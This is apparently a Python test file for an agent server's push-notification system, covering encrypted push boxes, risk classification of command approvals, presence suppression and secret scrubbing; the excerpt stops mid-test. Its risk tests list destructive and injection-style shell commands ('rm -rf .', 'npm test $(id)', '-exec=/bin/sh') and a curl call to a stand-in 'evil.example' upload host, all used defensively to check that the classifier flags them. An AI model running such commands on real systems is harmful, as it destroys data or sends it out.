"""Push crypto, stakes, presence, routes, closed-app delivery, scrubbing, dedup, caps, and cleanup."""

from __future__ import annotations

import argparse
import asyncio
import base64
import hashlib
import json
import time
from collections.abc import Awaitable, Callable
from pathlib import Path
from typing import Any

import httpx
import pytest
import websockets
from cryptography.hazmat.primitives import hashes
from cryptography.hazmat.primitives.asymmetric.x25519 import X25519PrivateKey
from cryptography.hazmat.primitives.ciphers.aead import AESGCM
from cryptography.hazmat.primitives.kdf.hkdf import HKDF
from websockets.datastructures import Headers
from websockets.http11 import Response

from hypergravity_server import notifications as notif_module
from hypergravity_server import relay as relay_module
from hypergravity_server import words
from hypergravity_server.agent import AgentRunner, ApprovalManager, QuestionManager, SessionBroadcaster
from hypergravity_server.config import (
    ServerConfig,
    decode_key,
    encode_key,
    load_or_create_config,
)
from hypergravity_server.db import Database, utc_now
from hypergravity_server.devices import Devices
from hypergravity_server.engine import Engine
from hypergravity_server.hyg.commands import Desk, status as hyg_status
from hypergravity_server.hyg.screen import Screen
from hypergravity_server.lmstudio import LMStudioClient
from hypergravity_server.main import create_app
from hypergravity_server.models import ApprovalRequest, ToolCallItem, UserQuestion
from hypergravity_server.noise import NoiseError, public
from hypergravity_server.notifications import Notifications, PushRegistrationRequest
from hypergravity_server.pairing import new_pairing_code, pairing_places
from hypergravity_server.projects import Projects
from hypergravity_server.push_crypto import collapse_id, open_box, seal_box
from hypergravity_server.relay import Relay
from hypergravity_server.work_details import fits_banner, is_at_stake, stake_of
from hypergravity_server.work_keeper import WorkKeeper
from tests.phone import DoorPhone, Keys
from tests.test_channel import free_socket

APNS_TOKEN = "aa" * 32
LIVE_TOKEN = "bb" * 16
START_TOKEN = "cc" * 16


class FakePushServer:
    """Minimal HTTP/1.1 stand-in for relay `/health` and `/v1/push/{roomId}`."""

    def __init__(self, *, apns_configured: bool = True) -> None:
        self.apns_configured = apns_configured
        self.requests: list[dict[str, Any]] = []
        self.health_hits = 0
        self.respond: Callable[[dict[str, Any]], tuple[int, dict[str, Any]]] = lambda req: (
            200,
            {"status": "sent"},
        )
        self.before_respond: Callable[[dict[str, Any]], Awaitable[None]] | None = None
        self._server: asyncio.Server | None = None
        self.port = 0

    @property
    def url(self) -> str:
        return f"http://127.0.0.1:{self.port}"

    async def __aenter__(self) -> FakePushServer:
        self._server = await asyncio.start_server(self._handle, "127.0.0.1", 0)
        sock = self._server.sockets[0]
        self.port = int(sock.getsockname()[1])
        return self

    async def __aexit__(self, *_: object) -> None:
        if self._server is not None:
            self._server.close()
            await self._server.wait_closed()

    async def _handle(self, reader: asyncio.StreamReader, writer: asyncio.StreamWriter) -> None:
        try:
            head = await reader.readuntil(b"\r\n\r\n")
            lines = head.decode("latin-1").split("\r\n")
            method, path, _ = lines[0].split(" ", 2)
            headers: dict[str, str] = {}
            for line in lines[1:]:
                if ":" in line:
                    k, v = line.split(":", 1)
                    headers[k.strip().lower()] = v.strip()
            length = int(headers.get("content-length") or 0)
            body = await reader.readexactly(length) if length else b""
            if method == "GET" and path == "/health":
                self.health_hits += 1
                code, payload = 200, {"status": "ok", "apns_configured": self.apns_configured}
            elif method == "POST" and path.startswith("/v1/push/"):
                parsed = json.loads(body.decode("utf-8")) if body else {}
                record = {"path": path, "headers": headers, "body": parsed}
                self.requests.append(record)
                if self.before_respond is not None:
                    await self.before_respond(record)
                code, payload = self.respond(record)
            else:
                code, payload = 404, {"status": "not_found"}
            raw = json.dumps(payload).encode("utf-8")
            phrase = {
                200: "OK",
                404: "Not Found",
                410: "Gone",
                413: "Payload Too Large",
                503: "Service Unavailable",
            }.get(code, "Status")
            writer.write(
                f"HTTP/1.1 {code} {phrase}\r\n"
                "Content-Type: application/json\r\n"
                f"Content-Length: {len(raw)}\r\n"
                "Connection: close\r\n\r\n".encode("latin-1")
                + raw
            )
            await writer.drain()
        except (asyncio.IncompleteReadError, ConnectionError, ValueError):
            pass
        finally:
            writer.close()
            try:
                await writer.wait_closed()
            except Exception:
                pass


class FakeRelayControl:
    def __init__(self, url: str | None, host_auth: str = "host-auth-token") -> None:
        self.url = url
        self.connected = True
        self.apns_configured = True
        self.apns_probed = True
        self.host_auth = host_auth
        self.reconnect_calls = 0
        self.reconnect_ok = True

    async def probe_health(self) -> bool:
        return self.apns_configured

    async def reconnect(self, timeout: float = 10.0) -> bool:
        self.reconnect_calls += 1
        return self.reconnect_ok


def _approval(
    command: str | None = None,
    *,
    tool: str = "run_command",
    sandboxed: bool | None = True,
    arguments: dict[str, Any] | None = None,
    aid: str = "a1",
    sid: str = "s1",
) -> ApprovalRequest:
    args = arguments if arguments is not None else ({"command": command} if command is not None else {})
    return ApprovalRequest(
        id=aid,
        session_id=sid,
        tool_call_id="t1",
        tool_name=tool,
        summary="",
        arguments_json=json.dumps(args),
        command=command,
        sandboxed=sandboxed,
        created_at=utc_now(),
    )


async def _until(predicate: Callable[[], Any], timeout: float = 30.0) -> None:
    loop = asyncio.get_running_loop()
    end = loop.time() + timeout
    while loop.time() < end:
        if predicate():
            return
        await asyncio.sleep(0.01)
    raise AssertionError("Timed out waiting for condition")


def _make_harness(
    tmp_path: Path,
    push_url: str,
    *,
    config: ServerConfig | None = None,
    db_path: Path | None = None,
    clock: Callable[[], float] | None = None,
    relay: FakeRelayControl | None = None,
) -> tuple[ServerConfig, Database, AgentRunner, WorkKeeper, Devices, Notifications, X25519PrivateKey, str]:
    mac_priv = X25519PrivateKey.generate()
    phone_priv = X25519PrivateKey.generate()
    secret = bytes(range(1, 33))
    phone_pub = public(phone_priv)
    dev_id = hashlib.sha256(phone_pub).hexdigest()[:16]
    cfg = config or ServerConfig(
        token="test-token-value-12345",
        default_workspace=str(tmp_path),
        mac_key=encode_key(mac_priv.private_bytes_raw()),
        wormhole_url=push_url,
        devices={
            dev_id: {
                "key": encode_key(phone_pub),
                "secret": encode_key(secret),
                "name": "Test Phone",
                "model": "iPhone",
                "app": "2.0",
                "paired_at": utc_now(),
                "last_seen": utc_now(),
            }
        },
    )
    db = Database(db_path or (tmp_path / "notif.db"))
    lm = LMStudioClient(base_url="http://127.0.0.1:9")
    agent = AgentRunner(
        db=db,
        lmstudio=lm,
        broadcaster=SessionBroadcaster(),
        approvals=ApprovalManager(),
        questions=QuestionManager(),
    )
    projects = Projects(db)
    work = WorkKeeper(agent, Engine(), projects)
    devices = Devices(cfg)
    relay_ctl = relay or FakeRelayControl(push_url)
    kwargs: dict[str, Any] = {
        "config": cfg,
        "db": db,
        "agent": agent,
        "work": work,
        "devices": devices,
        "relay": relay_ctl,
    }
    if clock is not None:
        kwargs["clock"] = clock
    notif = Notifications(**kwargs)
    return cfg, db, agent, work, devices, notif, phone_priv, dev_id


def _decrypt_box(box: str, cfg: ServerConfig, phone_priv: X25519PrivateKey, dev_id: str) -> dict[str, Any]:
    mac_pub = public(X25519PrivateKey.from_private_bytes(decode_key(cfg.mac_key)))
    secret = decode_key(cfg.devices[dev_id]["secret"])
    return json.loads(open_box(box, mac_pub=mac_pub, phone_priv=phone_priv, secret=secret).decode("utf-8"))


# ---------------------------------------------------------------------------
# Crypto
# ---------------------------------------------------------------------------


def test_push_box_round_trip_independent_check_and_tamper() -> None:
    mac_priv = X25519PrivateKey.from_private_bytes(bytes.fromhex("11" * 32))
    epk_priv = X25519PrivateKey.from_private_bytes(bytes.fromhex("22" * 32))
    phone_priv = X25519PrivateKey.from_private_bytes(bytes.fromhex("33" * 32))
    secret = bytes.fromhex("44" * 32)
    mac_pub = public(mac_priv)
    phone_pub = public(phone_priv)
    epk_pub = public(epk_priv)

    payload = {
        "v": 1,
        "kind": "alert",
        "event_id": "approval:7f3a1c",
        "session_id": "550e8400-e29b-41d4-a716-446655440000",
        "title": "Fix router clash",
        "project": "harbor-api",
        "body": "Deletes 14 files in dist, and does more",
        "why": "approval",
        "asks_id": "7f3a1c",
        "at_stake": True,
        "fits_banner": False,
        "may_always": False,
        "badge": 2,
        "quiet": False,
        "dismiss_ids": ["approval:6a1b2c"],
        "live": {"needs_you": 2, "working": 1, "ready": 0, "started_at": "2026-12-25T21:13:12Z"},
    }
    box = seal_box(payload, mac_priv=mac_priv, phone_pub=phone_pub, secret=secret, ephemeral=epk_priv)
    assert "=" not in box

    # Cross-check directly against the PushBox v1 specification.
    ss_e = epk_priv.exchange(phone_priv.public_key())
    ss_s = mac_priv.exchange(phone_priv.public_key())
    key = HKDF(
        algorithm=hashes.SHA256(),
        length=32,
        salt=epk_pub,
        info=b"HG3 push v1:" + mac_pub + phone_pub,
    ).derive(ss_e + ss_s + secret)
    raw = base64.urlsafe_b64decode(box + "=" * (-len(box) % 4))
    assert raw[0] == 1 and raw[1:33] == epk_pub
    expected_pt = json.dumps(payload, separators=(",", ":"), ensure_ascii=False).encode("utf-8")
    assert AESGCM(key).decrypt(bytes(12), raw[33:], b"HG3P\x01" + epk_pub) == expected_pt
    assert json.loads(open_box(box, mac_pub=mac_pub, phone_priv=phone_priv, secret=secret)) == payload

    # Tamper and wrong-key rejections.
    tampered = bytearray(raw)
    tampered[-1] ^= 0x01
    with pytest.raises(NoiseError):
        open_box(
            base64.urlsafe_b64encode(tampered).rstrip(b"=").decode("ascii"),
            mac_pub=mac_pub,
            phone_priv=phone_priv,
            secret=secret,
        )
    bad_ver = bytearray(raw)
    bad_ver[0] = 2
    with pytest.raises(NoiseError):
        open_box(
            base64.urlsafe_b64encode(bad_ver).rstrip(b"=").decode("ascii"),
            mac_pub=mac_pub,
            phone_priv=phone_priv,
            secret=secret,
        )
    with pytest.raises(NoiseError):
        open_box(box, mac_pub=mac_pub, phone_priv=phone_priv, secret=bytes.fromhex("55" * 32))
    with pytest.raises(NoiseError):
        open_box(box, mac_pub=mac_pub, phone_priv=X25519PrivateKey.generate(), secret=secret)

    cid = collapse_id(secret, "approval:7f3a1c")
    assert len(cid) == 16 and cid == hashlib.sha256(secret + b"approval:7f3a1c").hexdigest()[:16]


def test_push_vector_json() -> None:
    vector_path = Path(__file__).resolve().parents[2] / "tests" / "Tests" / "SharedTests" / "push_vector.json"
    vec = json.loads(vector_path.read_text(encoding="utf-8"))
    v_mac = X25519PrivateKey.from_private_bytes(bytes.fromhex(vec["mac_priv_hex"]))
    v_epk = X25519PrivateKey.from_private_bytes(bytes.fromhex(vec["ephemeral_priv_hex"]))
    v_phone = X25519PrivateKey.from_private_bytes(bytes.fromhex(vec["phone_priv_hex"]))
    v_secret = bytes.fromhex(vec["secret_hex"])
    v_pt = vec["plaintext_utf8"].encode("utf-8")
    assert public(v_mac).hex() == vec["mac_pub_hex"]
    assert public(v_phone).hex() == vec["phone_pub_hex"]
    assert public(v_epk).hex() == vec["ephemeral_pub_hex"]
    sealed = seal_box(v_pt, mac_priv=v_mac, phone_pub=public(v_phone), secret=v_secret, ephemeral=v_epk)
    assert sealed == vec["box"]
    assert open_box(vec["box"], mac_pub=public(v_mac), phone_priv=v_phone, secret=v_secret) == v_pt


# ---------------------------------------------------------------------------
# Stakes and fits_banner
# ---------------------------------------------------------------------------


@pytest.mark.parametrize(
    "command",
    [
        "pytest",
        "pytest -q tests/test_a.py",
        "npm test",
        "npm run lint",
        "pnpm test",
        "yarn test",
        "swift test",
        "swift build",
        "cargo test",
        "cargo check",
        "go test ./...",
        "make test",
        "xcodebuild test",
        "ruff check .",
        "eslint src",
        "tsc --noEmit",
        "ls -la",
        "cat README.md",
        "rg foo",
        "git status",
        "git diff --stat",
        "git log -n 5",
        "cd web && npm test",
        "pytest -q && ruff check .",
        "/usr/bin/pytest -q",
        "npm run -s lint",
        "npm run --silent test:unit",
        "make test -s",
        "make test --dry-run",
    ],
)
def test_is_at_stake_allows_only_safe_sandboxed_commands(command: str) -> None:
    assert is_at_stake(_approval(command, sandboxed=True), "/tmp") is False
    assert is_at_stake(_approval(command, sandboxed=False), "/tmp") is True
    assert is_at_stake(_approval(command, sandboxed=None), "/tmp") is True


@pytest.mark.parametrize(
    "command",
    [
        "/bin/rm -rf .",
        "unlink notes.txt",
        "shred notes.txt",
        "mv a.txt b.txt",
        "dd if=/dev/zero of=out",
        "find . -delete",
        "git clean -fdx",
        "git checkout -- .",
        "git restore a.txt",
        "git -C . push --force",
        "git -C . push",
        "env pytest",
        "command pytest",
        "sudo ls",
        "xargs cat",
        "python3 -c 'print(1)'",
        "node -e '1'",
        "sh -c 'ls'",
        "bash -c 'ls'",
        "zsh -c 'ls'",
        "curl https://example.com",
        "wget https://example.com",
        "ssh user@example.com ls",
        "scp a.txt user@example.com:/tmp/",
        "rsync a.txt user@example.com:/tmp/",
        "gh pr create",
        "npm publish",
        "twine upload dist/*",
        "npm test -- --force",
        "npm test --script-shell=/bin/sh",
        "npm run deploy",
        "npm run clean",
        "npm run -s deploy",
        "npm run --silent publish",
        "npm run --if-present clean",
        "npm run lint deploy",
        "npm run",
        "npm run -s",
        "./pytest",
        "/tmp/evil/pytest",
        "go test -exec=/bin/sh",
        "rg --pre=/bin/sh x",
        "make test --file=evil.mk",
        "make test SHELL=/bin/sh",
        "make test deploy",
        "make test clean",
        "make test -s deploy",
        "make test --",
        "pytest -c custom.ini",
        "pytest -cfoo.ini",
        "pytest -qc x",
        "pytest --eval=1",
        "eslint --fix .",
        "ruff check --fix .",
        "ruff format .",
        "tsc",
        "cd /other/dir && make test",
        "cd .. && pytest",
        "npm test; rm -rf .",
        "npm test | cat",
        "npm test $(id)",
        "npm test `id`",
        "npm test &",
        "npm test\nrm -rf .",
        "npm test\t-q",
        "npm test\u202e",
        "ls " + "a" * 80,
        "cd web",
    ],
)
def test_is_at_stake_rejects_risky_or_ambiguous_commands(command: str) -> None:
    assert is_at_stake(_approval(command, sandboxed=True), "/tmp") is True


def test_non_commands_and_fits_banner(tmp_path: Path) -> None:
    (tmp_path / "dist").mkdir()
    for i in range(14):
        (tmp_path / "dist" / f"{i}.js").write_text("")
    (tmp_path / "a.txt").write_text("a")
    (tmp_path / "b.txt").write_text("b")

    assert is_at_stake(_approval(tool="write_file", arguments={"path": "a.txt"}, sandboxed=True), str(tmp_path)) is True
    assert is_at_stake(_approval(tool="edit_file", arguments={"path": "a.txt"}, sandboxed=True), str(tmp_path)) is True
    assert is_at_stake(_approval(tool="web_fetch", arguments={"url": "https://example.com"}), str(tmp_path)) is True

    # Normalized and unwrapped stake lines.
    assert stake_of(_approval("/bin/rm -rf dist"), str(tmp_path)) == words.deletes_files(14, "dist")
    assert stake_of(_approval("/bin/rm -rf ."), str(tmp_path)).startswith("Deletes ")
    assert stake_of(_approval("sudo env FOO=1 /bin/rm -rf dist"), str(tmp_path)) == words.deletes_files(14, "dist")
    assert stake_of(_approval("xargs -0 /bin/rm -f"), str(tmp_path)) == words.DELETES_FILES
    assert stake_of(_approval("find . -delete"), str(tmp_path)) == words.DELETES_FILES
    assert stake_of(_approval("git clean -fdx"), str(tmp_path)) == words.THROWS_AWAY
    assert stake_of(_approval("git clean -fd -enode_modules"), str(tmp_path)) == words.THROWS_AWAY
    assert stake_of(_approval("git clean -fd -- -n"), str(tmp_path)) == words.THROWS_AWAY
    assert stake_of(_approval("git checkout -- ."), str(tmp_path)) == words.THROWS_AWAY
    assert stake_of(_approval("git restore a.txt"), str(tmp_path)) == words.THROWS_AWAY
    assert stake_of(_approval("git -C . push --force"), str(tmp_path)) == words.OVERWRITES_SERVER
    assert stake_of(_approval("git -C . push"), str(tmp_path)) == words.PUSHES
    assert stake_of(_approval('env -S "/bin/rm -rf ."'), str(tmp_path)).startswith("Deletes ")
    assert stake_of(_approval("mv a.txt b.txt"), str(tmp_path)) == words.OVERWRITES_FILES
    assert stake_of(_approval("dd if=/dev/zero of=out"), str(tmp_path)) == words.OVERWRITES_FILES
    assert stake_of(_approval("curl -X POST https://example.com/hook"), str(tmp_path)) == words.sends_data("example.com")
    assert stake_of(_approval("curl -sLo out.txt https://evil.example/upload"), str(tmp_path)) == words.sends_data("evil.example")
    assert stake_of(_approval("ssh user@example.com ls"), str(tmp_path)) == words.sends_data("example.com")
    assert stake_of(_approval("gh pr create"), str(tmp_path)) == words.sends_data("github.com")
    assert stake_of(_approval("npm publish"), str(tmp_path)) == words.sends_data("npmjs.org")
    assert stake_of(_approval("twine upload dist/*"), str(tmp_path)) == words.sends_data("pypi.org")

    # Verbatim fits_banner rules.
    safe = _approval("npm test")
    assert fits_banner(safe, stake_of(safe, str(tmp_path))) is True
    more = _approval("git add -A && git commit -m x && git push")
    more_line = stake_of(more, str(tmp_path))
    assert more_line == words.stake_and_more(words.PUSHES)
    assert fits_banner(more, more_line) is False
    with_cd = _approval("cd web && npm test")
    assert fits_banner(with_cd, stake_of(with_cd, str(tmp_path))) is False
    rm = _approval("rm -rf dist")
    assert fits_banner(rm, stake_of(rm, str(tmp_path))) is False
    assert fits_banner(_approval("npm test\nrm -rf ."), "npm test\nrm -rf .") is False
    assert fits_banner(_approval("npm test\u202e"), "npm test\u202e") is False
    assert fits_banner(_approval("ls " + "a" * 80), "ls " + "a" * 80) is False
    assert fits_banner(_approval(tool="write_file", arguments={"path": "a.txt"}), "a.txt") is False


# ---------------------------------------------------------------------------
# HTTP routes, device push lifecycle, presence, and hyg status
# ---------------------------------------------------------------------------


async def test_push_routes_auth_devices_status_and_rotate(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    async with FakePushServer(apns_configured=True) as fake:
        monkeypatch.setenv("HYPERGRAVITY_PUSH_URL", fake.url)
        monkeypatch.setenv("HYPERGRAVITY_CONFIG", str(tmp_path / "config.json"))
        config = load_or_create_config(tmp_path / "config.json")
        config.wormhole_url = fake.url
        listener = free_socket()
        app = create_app(
            config=config,
            db=Database(tmp_path / "db"),
            lmstudio=LMStudioClient(base_url="http://127.0.0.1:9"),
            enable_mdns=False,
            enable_wormhole=False,
            network=listener,
        )
        async with app.router.lifespan_context(app):
            transport = httpx.ASGITransport(app=app, client=("127.0.0.1", 1))
            async with httpx.AsyncClient(
                transport=transport,
                base_url="http://mac",
                headers={"Authorization": f"Bearer {config.token}"},
            ) as mac:
                assert (await mac.put("/api/devices/me/push", json={"apns_token": APNS_TOKEN})).status_code == 403
                assert (await mac.delete("/api/devices/me/push")).status_code == 403
                pres = await mac.post("/api/presence", json={"active": True, "idle_seconds": 2})
                assert pres.status_code == 200 and pres.json() == {"ok": True, "ttl_seconds": 60}

                places = pairing_places(config, lan_url="http://127.0.0.1:1", tailscale_url=None, relay_url=fake.url)
                link = new_pairing_code(config, app.state.devices, places)["pairing_uri"]
                keys = Keys.from_code(link)
                phone = await DoorPhone.connect(keys, listener.getsockname()[1])
                try:
                    reg = await phone.request(
                        "PUT",
                        "/api/devices/me/push",
                        json={
                            "apns_token": APNS_TOKEN,
                            "live_activity_token": LIVE_TOKEN,
                            "live_activity_start_token": START_TOKEN,
                            "environment": "sandbox",
                            "level": "needs_you",
                        },
                    )
                    assert reg.status == 200
                    assert reg.json() == {
                        "push_ready": True,
                        "relay_enabled": True,
                        "relay_connected": False,
                        "apns_configured": True,
                        "level": "needs_you",
                    }
                    phone_pres = await phone.request("POST", "/api/presence", json={"active": False})
                    assert phone_pres.status == 200 and phone_pres.json() == {"ok": True, "ttl_seconds": 60}

                    (row,) = (await mac.get("/api/devices")).json()["devices"]
                    assert row["has_push"] is True
                    status = (await mac.get("/api/status")).json()
                    assert status["push_ready"] is True and status["push_devices"] == 1

                    # hyg status prints one quiet push line when paired push devices exist.
                    lines: list[str] = []

                    class StubMac:
                        async def get(self, path: str, **_: Any) -> Any:
                            if path == "/api/status":
                                return status
                            if path == "/api/models":
                                return {"models": []}
                            return {"sessions": []}

                    screen = Screen()
                    screen.tell = lines.append  # type: ignore[method-assign]
                    await hyg_status(Desk(StubMac(), screen, None, argparse.Namespace()))  # type: ignore[arg-type]
                    assert words.push_ready(1) in lines

                    # Waiting variant when relay/APNs is not ready.
                    lines.clear()
                    status_waiting = {**status, "push_ready": False}

                    class WaitingMac(StubMac):
                        async def get(self, path: str, **more: Any) -> Any:
                            return status_waiting if path == "/api/status" else await super().get(path, **more)

                    await hyg_status(Desk(WaitingMac(), screen, None, argparse.Namespace()))  # type: ignore[arg-type]
                    assert words.PUSH_WAITING in lines

                    cleared = await phone.request("DELETE", "/api/devices/me/push")
                    assert cleared.status == 200 and cleared.json() == {"cleared": True}
                    (row,) = (await mac.get("/api/devices")).json()["devices"]
                    assert row["has_push"] is False
                    assert (await mac.get("/api/status")).json()["push_devices"] == 0

                    # Re-register and confirm device deletion clears device_push.
                    await phone.request("PUT", "/api/devices/me/push", json={"apns_token": APNS_TOKEN})
                    assert await app.state.db.get_device_push(keys.id) is not None
                    await mac.delete(f"/api/devices/{keys.id}")
                    assert await app.state.db.get_device_push(keys.id) is None
                finally:
                    await phone.leave()

                # Rotate wipes all device_push rows.
                link2 = new_pairing_code(config, app.state.devices, places)["pairing_uri"]
                keys2 = Keys.from_code(link2)
                phone2 = await DoorPhone.connect(keys2, listener.getsockname()[1])
                await phone2.request("PUT", "/api/devices/me/push", json={"apns_token": APNS_TOKEN})
                assert await app.state.db.get_device_push(keys2.id) is not None
                await mac.post("/api/pairing/rotate")
                assert await app.state.db.list_device_pushes() == []


# ---------------------------------------------------------------------------
# Closed-app triggering, secret scrubbing, dedup, suppression, caps, clear, 410, 404
# ---------------------------------------------------------------------------


async def test_closed_app_firing_with_zero_listeners_and_secret_scrubbing(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    project = tmp_path / "harbor-api"
    project.mkdir()
    (project / ".env").write_text("API_SECRET=winter2026\n")

    async with FakePushServer(apns_configured=True) as fake:
        monkeypatch.setenv("HYPERGRAVITY_PUSH_URL", fake.url)
        cfg, db, agent, work, devices, notif, phone_priv, dev_id = _make_harness(tmp_path, fake.url)
        await db.init()
        await notif.start()
        try:
            await notif.register(
                dev_id,
                PushRegistrationRequest(
                    apns_token=APNS_TOKEN,
                    live_activity_start_token=START_TOKEN,
                    environment="production",
                    level="needs_you",
                ),
            )
            session = await db.create_session(
                title="Deploy winter2026 fix",
                workspace_path=str(project),
                agent_id="local",
                model_id="default",
            )
            await work.created(session)
            assert not agent.broadcaster.has_listeners(session.id)

            # _is_stale schedules a look when the record has work even with zero listeners.
            work._records[session.id].touched = ["a.py"]
            work._is_stale(session.id)
            assert work.live(session.id).later is not None

            approval = _approval("echo winter2026", sid=session.id, aid="sec1", sandboxed=True)
            fut = await agent.wait_for_approval(approval, "run-1")
            await db.create_approval(approval)
            await agent.broadcaster.broadcast(
                session.id, {"type": "approval_required", "approval": approval.model_dump()}
            )
            await _until(lambda: any(r["body"]["push_type"] == "alert" for r in fake.requests))
            await _until(lambda: any(r["body"]["push_type"] == "liveactivity" for r in fake.requests))

            alert_req = next(r for r in fake.requests if r["body"]["push_type"] == "alert")
            payload = _decrypt_box(alert_req["body"]["box"], cfg, phone_priv, dev_id)
            assert "winter2026" not in json.dumps(payload)
            assert payload["fits_banner"] is False
            assert payload["badge"] == 1
            assert payload["event_id"] == "approval:sec1"
            assert payload["asks_id"] == "sec1"
            assert payload["at_stake"] is True

            # Work.line is scrubbed too.
            seen_work = work.work_for(agent.with_status(session))
            assert "winter2026" not in seen_work.line
            assert seen_work.asks is not None and seen_work.asks.fits_banner is False

            # Direct liveactivity payload carries counts and phase only (no other strings).
            live_req = next(r for r in fake.requests if r["body"]["push_type"] == "liveactivity")
            assert live_req["body"]["live_event"] == "start"
            assert live_req["body"]["apns_token"] == START_TOKEN
            assert live_req["body"]["box"] is None
            live_state = live_req["body"]["live_state"]
            assert live_state["phase"] == "needs_you"
            assert live_state["needs_you"] == 1
            assert all(k == "phase" or not isinstance(v, str) for k, v in live_state.items())
            fut.cancel()
        finally:
            await notif.close()
            await work.close()


async def test_dedup_across_restart(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    db_path = tmp_path / "shared.db"
    async with FakePushServer(apns_configured=True) as fake:
        monkeypatch.setenv("HYPERGRAVITY_PUSH_URL", fake.url)
        monkeypatch.setattr(notif_module, "COALESCE_SECONDS", 0.02)

        cfg, db, agent, work, devices, notif, phone_priv, dev_id = _make_harness(
            tmp_path, fake.url, db_path=db_path
        )
        await db.init()
        await notif.start()
        await notif.register(dev_id, PushRegistrationRequest(apns_token=APNS_TOKEN, level="needs_you"))
        session = await db.create_session(title="Broken run", workspace_path=str(tmp_path), model_id="m")
        await db.begin_run(session.id, "2026-12-25T10:00:00Z")
        await db.end_run(session.id, "error", "Server failed.")
        session = await db.get_session(session.id) or session
        await work.created(session)
        current_work = work.work_for(session)
        assert current_work.event_id is not None
        await notif.on_work(session, current_work)
        await _until(lambda: len(fake.requests) == 1)
        await notif.close()
        await work.close()

        # Restart with a fresh Notifications instance on the same SQLite database.
        _, db2, agent2, work2, _, notif2, _, _ = _make_harness(
            tmp_path, fake.url, config=cfg, db_path=db_path
        )
        await notif2.start()
        await work2.start()
        try:
            await notif2.on_work(session, current_work)
            await asyncio.sleep(0.1)
            assert len(fake.requests) == 1
        finally:
            await notif2.close()
            await work2.close()


async def test_presence_suppression_mac_and_phone(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    now = [100.0]
    async with FakePushServer(apns_configured=True) as fake:
        monkeypatch.setenv("HYPERGRAVITY_PUSH_URL", fake.url)
        cfg, db, agent, work, devices, notif, phone_priv, dev_id = _make_harness(
            tmp_path, fake.url, clock=lambda: now[0]
        )
        await db.init()
        await notif.start()
        try:
            await notif.register(
                dev_id,
                PushRegistrationRequest(
                    apns_token=APNS_TOKEN,
                    live_activity_token=LIVE_TOKEN,
                    level="needs_you",
                ),
            )
            s1 = await db.create_session(title="One", workspace_path=str(tmp_path), model_id="m")
            await work.created(s1)

            # Mac active with idle_seconds < 60 suppresses alerts but still sends liveactivity.
            notif.report_presence("mac", active=True, session_id=s1.id, idle_seconds=10)
            a1 = _approval("npm test", sid=s1.id, aid="p1", sandboxed=True)
            f1 = await agent.wait_for_approval(a1, "r1")
            await db.create_approval(a1)
            await agent.broadcaster.broadcast(s1.id, {"type": "approval_required", "approval": a1.model_dump()})
            await _until(lambda: any(r["body"]["push_type"] == "liveactivity" for r in fake.requests))
            await asyncio.sleep(0.08)
            assert not any(r["body"]["push_type"] == "alert" for r in fake.requests)
            f1.cancel()
            await agent.broadcaster.broadcast(s1.id, {"type": "approval_cancelled", "approval_id": "p1"})

            # Advancing past 60 s TTL lets alerts through again.
            now[0] += 61.0
            a2 = _approval("npm test", sid=s1.id, aid="p2", sandboxed=True)
            f2 = await agent.wait_for_approval(a2, "r2")
            await db.create_approval(a2)
            await agent.broadcaster.broadcast(s1.id, {"type": "approval_required", "approval": a2.model_dump()})
            await _until(lambda: sum(1 for r in fake.requests if r["body"]["push_type"] == "alert") == 1)
            f2.cancel()

            # Mac idle >= 60 s does not suppress alerts; phone active suppresses only that phone.
            s2 = await db.create_session(title="Two", workspace_path=str(tmp_path), model_id="m")
            await work.created(s2)
            notif.report_presence("mac", active=True, session_id=s2.id, idle_seconds=60)
            notif.report_presence(dev_id, active=True, session_id=s2.id)
            a3 = _approval("npm test", sid=s2.id, aid="p3", sandboxed=True)
            f3 = await agent.wait_for_approval(a3, "r3")
            await db.create_approval(a3)
            await agent.broadcaster.broadcast(s2.id, {"type": "approval_required", "approval": a3.model_dump()})
            await asyncio.sleep(0.08)
            assert sum(1 for r in fake.requests if r["body"]["push_type"] == "alert") == 1
            f3.cancel()
            await agent.broadcaster.broadcast(s2.id, {"type": "approval_cancelled", "approval_id": "p3"})

            # Once the phone is no longer active, alerts resume.
            notif.report_presence(dev_id, active=False)
            a4 = _approval("npm test", sid=s2.id, aid="p4", sandboxed=True)
            f4 = await agent.wait_for_approval(a4, "r4")
            await db.create_approval(a4)
            await agent.broadcaster.broadcast(s2.id, {"type": "approval_required", "approval": a4.model_dump()})
            await _until(lambda: sum(1 for r in fake.requests if r["body"]["push_type"] == "alert") == 2)
            f4.cancel()
        finally:
            await notif.close()
            await work.close()


async def test_coalescing_and_six_per_minute_cap_summary(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    now = [100.0]
    async with FakePushServer(apns_configured=True) as fake:
        monkeypatch.setenv("HYPERGRAVITY_PUSH_URL", fake.url)
        monkeypatch.setattr(notif_module, "COALESCE_SECONDS", 0.08)
        monkeypatch.setattr(notif_module, "DEVICE_MIN_WINDOW", 0.2)

        cfg, db, agent, work, devices, notif, phone_priv, dev_id = _make_harness(
            tmp_path, fake.url, clock=lambda: now[0]
        )
        await db.init()
        await notif.start()
        try:
            await notif.register(dev_id, PushRegistrationRequest(apns_token=APNS_TOKEN, level="also_ready"))

            # Coalescing: rapid non-approval transitions collapse so only the newer event sends once.
            sc = await db.create_session(title="Coalesced", workspace_path=str(tmp_path), model_id="m")
            await work.created(sc)
            await db.begin_run(sc.id, "2026-12-25T10:00:00Z")
            await db.end_run(sc.id, "error", "First failure.")
            sc_failed = await db.get_session(sc.id) or sc
            work.is_news(sc.id)
            first_work = work.work_for(sc_failed)
            assert first_work.state == "needs_you" and first_work.event_id is not None
            await notif.on_work(sc_failed, first_work)
            await asyncio.sleep(0.02)
            assert fake.requests == []

            await db.begin_run(sc.id, "2026-12-25T10:00:05Z")
            await db.end_run(sc.id, "completed")
            sc_ready = await db.get_session(sc.id) or sc
            work.is_news(sc.id)
            ready_work = work.work_for(sc_ready)
            assert ready_work.state == "ready" and ready_work.event_id is not None
            assert ready_work.event_id != first_work.event_id
            await notif.on_work(sc_ready, ready_work)
            await _until(lambda: len(fake.requests) == 1)
            await asyncio.sleep(0.12)
            assert len(fake.requests) == 1
            sent_payload = _decrypt_box(fake.requests[0]["body"]["box"], cfg, phone_priv, dev_id)
            assert sent_payload["event_id"] == ready_work.event_id

            # Advance past the 60 s device window (and clear records) before testing the 6/min burst.
